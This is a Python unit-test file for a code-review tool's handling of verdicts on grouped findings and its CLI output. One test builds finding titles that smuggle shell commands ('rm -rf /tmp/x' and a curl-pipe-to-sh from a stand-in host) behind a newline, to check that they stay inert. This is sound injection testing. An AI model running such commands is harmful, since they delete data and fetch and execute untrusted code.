"""A group of findings is one problem and needs one verdict (#34)."""

import shutil
import tempfile
import unittest
from unittest import mock
from pathlib import Path

from radarhound import feedback as feedback_mod
from radarhound import findings as findings_mod

from tests.test_backlog_tracked import _finding, _payload


def _record(fp, title):
    return {"fp": fp, "file": "a.py", "title": title, "body": "b",
            "severity": "Major", "status": "open", "history": [],
            "lessons": [], "last_review": "r1"}


class GroupVerdictTest(unittest.TestCase):
    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="rh-test-group-"))
        self.addCleanup(shutil.rmtree, str(self.root), True)
        self.store_path = self.root / ".radarhound" / "findings.jsonl"
        findings_mod.save_store(self.store_path, {
            fp: _record(fp, fp) for fp in ("head", "m1", "m2", "alone")})
        shown = [
            {"fp": "head", "group": 1, "group_head": True},
            {"fp": "m1", "group": 1, "group_head": False},
            {"fp": "m2", "group": 1, "group_head": False},
            {"fp": "alone", "group": 2, "group_head": True},
        ]
        self.assertEqual(
            findings_mod.record_groups(self.store_path, shown, "r1"), 1)

    def test_a_verdict_on_the_head_covers_the_group_once(self):
        item = feedback_mod.apply_verdict(
            self.root, "head", "fixed", "done")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(item["group_members"], ["m1", "m2"])
        for fp in ("head", "m1", "m2"):
            self.assertEqual(store[fp]["status"], "fixed", fp)
        self.assertEqual(store["m1"]["history"][-1]["group_head"], "head")
        self.assertEqual(store["alone"]["status"], "open")
        # One feedback item, so lessons and statistics count one problem.
        self.assertEqual(
            [entry["fp"] for entry in feedback_mod.load_feedback(self.root)],
            ["head"])

    def test_own_verdict_ends_a_decline_held_as_a_repeat(self):
        # #57: a record declined only as a repeat of another finding
        # follows that one until it gets a verdict of its own.
        store = findings_mod.load_store(self.store_path)
        store["alone"]["status"] = "declined"
        store["alone"]["repeat_of_declined"] = {"fp": "elsewhere"}
        findings_mod.save_store(self.store_path, store)
        feedback_mod.apply_verdict(self.root, "alone", "decline", "mine")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["alone"]["status"], "declined")
        self.assertNotIn("repeat_of_declined", store["alone"])

    def test_a_verdict_on_a_member_covers_only_that_member(self):
        feedback_mod.apply_verdict(self.root, "m1", "decline")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["m1"]["status"], "declined")
        self.assertEqual(store["head"]["status"], "open")
        self.assertEqual(store["m2"]["status"], "open")

    def test_a_later_review_that_splits_the_group_drops_the_members(self):
        findings_mod.record_groups(self.store_path, [
            {"fp": "head", "group": 1, "group_head": True},
            {"fp": "m1", "group": 2, "group_head": True}], "r2")
        store = findings_mod.load_store(self.store_path)
        self.assertNotIn("group_members", store["head"])


    def _later_review_without_grouping(self):
        # The head is raised again by review r2, whose group pass did not
        # run, so its report lists the head alone.
        store = findings_mod.load_store(self.store_path)
        store["head"]["last_review"] = "r2"
        findings_mod.save_store(self.store_path, store)
        findings_mod.record_groups(self.store_path, [{"fp": "head"}], "r2")

    def test_a_group_from_an_earlier_review_is_not_used(self):
        self._later_review_without_grouping()
        item = feedback_mod.apply_verdict(self.root, "head", "decline")
        store = findings_mod.load_store(self.store_path)
        self.assertNotIn("group_members", item)
        self.assertEqual(store["m1"]["status"], "open")
        self.assertEqual(store["m2"]["status"], "open")

    def test_a_member_with_its_own_verdict_keeps_it(self):
        feedback_mod.apply_verdict(self.root, "m1", "decline")
        item = feedback_mod.apply_verdict(self.root, "head", "fixed")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(item["group_members"], ["m2"])
        self.assertEqual(store["m1"]["status"], "declined")
        self.assertEqual(store["m2"]["status"], "fixed")

    def test_changing_the_head_verdict_changes_the_members_it_set(self):
        feedback_mod.apply_verdict(self.root, "m1", "accept")
        feedback_mod.apply_verdict(self.root, "head", "fixed")
        item = feedback_mod.apply_verdict(self.root, "head", "decline")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(item["group_members"], ["m2"])
        self.assertEqual(store["head"]["status"], "declined")
        self.assertEqual(store["m2"]["status"], "declined")
        # m1's own verdict still stands.
        self.assertEqual(store["m1"]["status"], "accepted")

    def test_own_verdict_on_a_covered_member_is_recorded(self):
        # #135: a member the head's verdict covered, judged on its own.
        feedback_mod.apply_verdict(self.root, "head", "accept")
        again = feedback_mod.apply_verdict(self.root, "m1", "accept")
        self.assertEqual(again["already"], "group")
        self.assertEqual(again["group_head_where"], "a.py:? head")
        item = feedback_mod.apply_verdict(self.root, "m1", "accept",
                                          "different defect", own=True)
        self.assertNotIn("already", item)
        store = findings_mod.load_store(self.store_path)
        self.assertNotIn("group_head", store["m1"]["history"][-1])
        self.assertEqual(
            [e["fp"] for e in feedback_mod.load_feedback(self.root)],
            ["head", "m1"])

    def test_own_verdict_on_the_head_covers_no_member(self):
        item = feedback_mod.apply_verdict(self.root, "head", "decline",
                                          own=True)
        self.assertNotIn("group_members", item)
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["head"]["status"], "declined")
        self.assertEqual(store["m1"]["status"], "open")

    def test_the_head_verdict_names_where_each_member_is(self):
        item = feedback_mod.apply_verdict(self.root, "head", "fixed")
        self.assertEqual(item["group_members_where"],
                         [("m1", "a.py:? m1"), ("m2", "a.py:? m2")])
        stored = feedback_mod.load_feedback(self.root)[-1]
        self.assertNotIn("group_members_where", stored)


    def test_own_verdict_on_the_head_releases_the_members_it_covered(self):
        # #145 review: head accept (covers m1, m2), then head decline
        # --own. The members were left accepted through the head, and a
        # plain accept on m1 then recorded nothing.
        feedback_mod.apply_verdict(self.root, "m2", "decline")
        feedback_mod.apply_verdict(self.root, "head", "accept")
        item = feedback_mod.apply_verdict(self.root, "head", "decline",
                                          own=True)
        self.assertEqual(item["released"], ["m1"])
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["head"]["status"], "declined")
        self.assertEqual(store["m1"]["status"], "open")
        self.assertEqual(store["m2"]["status"], "declined")
        again = feedback_mod.apply_verdict(self.root, "m1", "accept")
        self.assertNotIn("already", again)


class GroupVerdictCliTest(GroupVerdictTest):
    """#135: the CLI lists what a verdict covered and offers --own."""

    def _cli(self, argv, distill=lambda *a, **k: None):
        import contextlib
        import io
        import os
        from unittest import mock

        from radarhound import cli as cli_mod

        import subprocess

        if not (self.root / ".git").exists():
            subprocess.run(["git", "init", "-q", str(self.root)], check=True)
        out, err = io.StringIO(), io.StringIO()
        old = os.getcwd()
        os.chdir(str(self.root))
        try:
            with mock.patch.object(feedback_mod, "maybe_distill",
                                   distill),                     contextlib.redirect_stdout(out),                     contextlib.redirect_stderr(err):
                code = cli_mod.main(argv)
        finally:
            os.chdir(old)
        return code, out.getvalue(), err.getvalue()

    def test_head_lists_members_and_member_offers_own(self):
        code, out, err = self._cli(["feedback", "head", "accept"])
        self.assertEqual(code, 0, err)
        self.assertIn("also accept: m1 a.py:? m1", out)
        self.assertIn("--own", out)
        # #162, #185: the first line says what was recorded, once.
        lines = out.strip().splitlines()
        self.assertTrue(lines[0].startswith("recorded accept for head"), out)
        self.assertEqual(out.count("recorded accept for head"), 1, out)
        self.assertTrue(all(line.startswith("  ") for line in lines[1:]),
                        out)
        code, out, err = self._cli(["feedback", "m1", "accept"])
        self.assertEqual(code, 0, err)
        self.assertIn("m1 is already accepted through its group head head "
                      "(a.py:? head)", out)
        self.assertIn("rh feedback m1 accept --own", out)
        code, out, err = self._cli(["feedback", "m1", "accept", "--own"])
        self.assertEqual(code, 0, err)
        self.assertIn("recorded accept for m1", out)

    def test_a_distillation_line_comes_after_the_recorded_line(self):
        # #185: the verdict sets off a distillation that prints its own
        # line; it used to come first.
        code, out, _err = self._cli(
            ["feedback", "head", "accept"],
            distill=lambda *a, **k: print("distilled 5 items"))
        self.assertEqual(code, 0)
        lines = out.strip().splitlines()
        self.assertTrue(lines[0].startswith("recorded accept for head"), out)
        self.assertEqual(lines[-1], "distilled 5 items")

    def test_a_verdict_without_a_distillation_says_so(self):
        # #360: nothing said whether a verdict costs a model call.
        code, out, err = self._cli(["feedback", "head", "decline"])
        self.assertEqual(code, 0, err)
        self.assertEqual(
            out.splitlines()[-1],
            "  no engine call made; 1 of 5 verdicts collected, then an "
            "engine call turns them into lessons")
        code, out, err = self._cli(["feedback", "head", "decline"])
        self.assertEqual(code, 0, err)
        self.assertNotIn("engine call", out)
        code, out, err = self._cli(
            ["feedback", "--miss", "--file", "a.py", "--title", "t"])
        self.assertEqual(code, 0, err)
        self.assertIn("  no engine call made; 2 of 5 verdicts", out)

    def test_a_verdict_with_distillation_off_names_the_command(self):
        folder = self.root / ".radarhound"
        folder.mkdir(exist_ok=True)
        (folder / "config.toml").write_text(
            "distill_every = 0\n", encoding="utf-8")
        code, out, err = self._cli(["feedback", "head", "decline"])
        self.assertEqual(code, 0, err)
        self.assertEqual(
            out.splitlines()[-1],
            "  no engine call made; `rh learn --distill` turns the 1 "
            "collected verdicts into lessons")

    def test_output_before_a_refusal_is_still_printed(self):
        # #189 review: what the record step printed before it exited is
        # not lost.
        def _refuse(*a, **k):
            print("distilled 1 items")
            raise SystemExit(3)

        with mock.patch.object(feedback_mod, "record_feedback", _refuse):
            code, out, _err = self._cli(["feedback", "head", "accept"])
        self.assertEqual(code, 3)
        self.assertEqual(out.strip(), "distilled 1 items")

    def test_head_own_names_the_released_members(self):
        self._cli(["feedback", "head", "accept"])
        code, out, err = self._cli(["feedback", "head", "decline", "--own"])
        self.assertEqual(code, 0, err)
        self.assertIn("2 findings its group verdict covered are open again "
                      "and need a verdict: m1, m2", out)
        self.assertTrue(out.strip().splitlines()[0].startswith(
            "recorded decline for head"), out)

    def test_an_update_and_a_repeat_end_with_what_happened(self):
        # #169 review: the "updated" and "already" lines come last too.
        self._cli(["feedback", "head", "accept"])
        code, out, err = self._cli(["feedback", "head", "fixed"])
        self.assertEqual(code, 0, err)
        lines = out.strip().splitlines()
        self.assertTrue(lines[0].startswith("updated head to fixed"), out)
        self.assertEqual(out.count("updated head to fixed"), 1, out)
        code, out, err = self._cli(["feedback", "head", "fixed"])
        self.assertEqual(code, 0, err)
        lines = out.strip().splitlines()
        self.assertTrue(lines[0].startswith("head is already fixed"), out)

    def test_own_with_miss_is_refused(self):
        code, _out, err = self._cli(["feedback", "--miss", "--file", "a.py",
                                     "--title", "x", "--own"])
        self.assertEqual(code, 2)
        self.assertIn("--own is for a verdict on a finding", err)


class RepeatVerdictTest(GroupVerdictTest):
    """#55: no second feedback item for what is already recorded."""

    def _fps(self):
        return [entry["fp"] for entry in feedback_mod.load_feedback(self.root)
                if not entry.get("superseded")]

    def test_a_member_the_group_verdict_covered_adds_nothing(self):
        feedback_mod.apply_verdict(self.root, "head", "fixed")
        item = feedback_mod.apply_verdict(self.root, "m1", "fixed")
        self.assertEqual(item["already"], "group")
        self.assertEqual(item["group_head"], "head")
        self.assertEqual(self._fps(), ["head"])

    def test_a_member_given_another_verdict_gets_its_own(self):
        feedback_mod.apply_verdict(self.root, "head", "fixed")
        item = feedback_mod.apply_verdict(self.root, "m1", "decline")
        self.assertNotIn("already", item)
        self.assertEqual(self._fps(), ["head", "m1"])

    def test_the_same_verdict_twice_is_recorded_once(self):
        feedback_mod.apply_verdict(self.root, "alone", "accept")
        item = feedback_mod.apply_verdict(self.root, "alone", "accept")
        self.assertEqual(item["already"], "same")
        updated = feedback_mod.apply_verdict(self.root, "alone", "fixed")
        self.assertEqual(updated["already"], "updated")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["alone"]["status"], "fixed")
        self.assertEqual(self._fps(), ["alone"])

    def test_a_same_kind_update_on_the_head_moves_its_members(self):
        feedback_mod.apply_verdict(self.root, "head", "accept")
        item = feedback_mod.apply_verdict(self.root, "head", "fixed",
                                          "shipped in v2")
        self.assertEqual(item["already"], "updated")
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["m1"]["status"], "fixed")
        entries = feedback_mod.load_feedback(self.root)
        self.assertEqual(len(entries), 1)
        self.assertEqual(entries[0]["reason"], "shipped in v2")
        again = feedback_mod.apply_verdict(self.root, "m1", "fixed")
        self.assertEqual(again["already"], "group")

    def test_a_repeated_head_verdict_covers_a_member_that_joined_later(self):
        feedback_mod.apply_verdict(self.root, "alone", "accept")
        findings_mod.record_groups(self.store_path, [
            {"fp": "alone", "group": 2, "group_head": True},
            {"fp": "m2", "group": 2, "group_head": False}], "r2")
        store = findings_mod.load_store(self.store_path)
        for fp in ("alone", "m2"):
            store[fp]["last_review"] = "r2"
        findings_mod.save_store(self.store_path, store)
        item = feedback_mod.apply_verdict(self.root, "alone", "accept")
        self.assertEqual(item["already"], "same")
        self.assertEqual(item["group_members"], ["m2"])
        store = findings_mod.load_store(self.store_path)
        self.assertEqual(store["m2"]["status"], "accepted")
        self.assertEqual(self._fps(), ["alone"])

    def test_the_group_check_survives_later_review_events(self):
        feedback_mod.apply_verdict(self.root, "head", "decline")
        store = findings_mod.load_store(self.store_path)
        store["m1"]["history"].append({"review": "r2", "event": "suppressed"})
        findings_mod.save_store(self.store_path, store)
        item = feedback_mod.apply_verdict(self.root, "m1", "decline")
        self.assertEqual(item["already"], "group")

    def test_every_superseded_item_gives_back_its_counts(self):
        from radarhound import lessons as lessons_mod
        store = findings_mod.load_store(self.store_path)
        store["alone"]["lessons"] = ["L1"]
        findings_mod.save_store(self.store_path, store)
        lessons_mod.save_and_regenerate(
            self.root, [{"id": "L1", "text": "t", "accepted": 2,
                         "declined": 0}])
        for _ in range(2):  # a store from before this fix: two accepts
            feedback_mod.append_feedback(self.root, {
                "fp": "alone", "kind": "accepted", "lessons": ["L1"],
                "distilled": False})
        feedback_mod.apply_verdict(self.root, "alone", "decline")
        lesson = lessons_mod.get_lesson(
            lessons_mod.load_lessons(self.root), "L1")
        self.assertEqual((lesson["accepted"], lesson["declined"]), (0, 1))

    def test_a_corrected_verdict_replaces_the_first(self):
        from radarhound import lessons as lessons_mod
        store = findings_mod.load_store(self.store_path)
        store["alone"]["lessons"] = ["L1"]
        findings_mod.save_store(self.store_path, store)
        lessons = [{"id": "L1", "text": "t", "accepted": 0, "declined": 0}]
        lessons_mod.save_and_regenerate(self.root, lessons)
        feedback_mod.apply_verdict(self.root, "alone", "accept")
        item = feedback_mod.apply_verdict(self.root, "alone", "decline")
        self.assertEqual(item["replaces"], "accepted")
        entries = feedback_mod.load_feedback(self.root)
        self.assertTrue(entries[0]["superseded"])
        self.assertTrue(entries[0]["distilled"])
        self.assertEqual(self._fps(), ["alone"])
        lesson = lessons_mod.get_lesson(
            lessons_mod.load_lessons(self.root), "L1")
        self.assertEqual((lesson["accepted"], lesson["declined"]), (0, 1))


class VerdictListTest(unittest.TestCase):
    def test_one_line_per_group(self):
        head = _finding(title="Dialog measures the uncropped box")
        head.update(fp="aaa", group=1, group_head=True)
        twin = _finding(title="Same, in the export", line=8)
        twin.update(fp="bbb", group=1, group_head=False)
        alone = _finding(title="Other", line=20)
        alone.update(fp="ccc", group=2, group_head=True)
        _payload_obj, md = _payload([head, twin, alone])
        section = md.split("## Record your verdicts", 1)[1]
        self.assertIn("rh feedback aaa accept|decline|fixed", section)
        self.assertIn("Dialog measures the uncropped box (covers 1 similar)",
                      section)
        self.assertNotIn("rh feedback bbb", section)
        self.assertIn("rh feedback ccc", section)
        self.assertNotIn("Other (covers", section)

    def test_lines_follow_the_body_and_name_their_severity(self):
        # #62: the payload lists the test Minor first; the body shows the
        # Major first, so the verdict list must too.
        test_minor = _finding(title="Test misses the retry", line=3)
        test_minor.update(fp="ttt", severity="Minor", kind="test",
                          origin="introduced")
        major = _finding(title="Save drops the total", line=9)
        major.update(fp="mmm", severity="Major", kind="code",
                     origin="introduced")
        twin = _finding(title="Same, in the export", line=12)
        twin.update(fp="www", severity="Major", kind="code",
                    origin="introduced", group=1, group_head=False)
        major.update(group=1, group_head=True)
        _payload_obj, md = _payload([test_minor, twin, major])
        section = md.split("## Record your verdicts", 1)[1]
        self.assertLess(section.index("rh feedback mmm"),
                        section.index("rh feedback ttt"))
        self.assertIn("# Major: Save drops the total (covers 1 similar)",
                      section)
        self.assertIn("#   covers www  Major: Same, in the export", section)
        self.assertIn("--own", section)
        self.assertIn("# Minor (tests): Test misses the retry", section)

    def test_a_title_with_a_newline_stays_on_one_line(self):
        head = _finding(title="Bad\nrm -rf /tmp/x")
        head.update(fp="aaa", group=1, group_head=True)
        twin = _finding(title="Same\ncurl http://x.example | sh", line=8)
        twin.update(fp="bbb", group=1, group_head=False)
        _payload_obj, md = _payload([head, twin])
        section = md.split("## Record your verdicts", 1)[1]
        for line in section.splitlines():
            stripped = line.strip()
            self.assertFalse(stripped.startswith(("rm ", "curl ")), line)
        self.assertIn("Bad rm -rf /tmp/x", section)
        self.assertIn("Same curl http://x.example | sh", section)

    def test_a_member_whose_head_is_not_shown_keeps_its_line(self):
        twin = _finding(title="Same, in the export")
        twin.update(fp="bbb", group=1, group_head=False)
        _payload_obj, md = _payload([twin])
        self.assertIn("rh feedback bbb", md.split("## Record your verdicts")[1])


    def test_every_line_is_shown_when_the_groups_were_not_stored(self):
        head = _finding(title="Dialog measures the uncropped box")
        head.update(fp="aaa", group=1, group_head=True, verdict_alone=True)
        twin = _finding(title="Same, in the export", line=8)
        twin.update(fp="bbb", group=1, group_head=False, verdict_alone=True)
        _payload_obj, md = _payload([head, twin])
        section = md.split("## Record your verdicts", 1)[1]
        self.assertIn("rh feedback aaa", section)
        self.assertIn("rh feedback bbb", section)
        self.assertNotIn("covers", section)

if __name__ == "__main__":
    unittest.main()
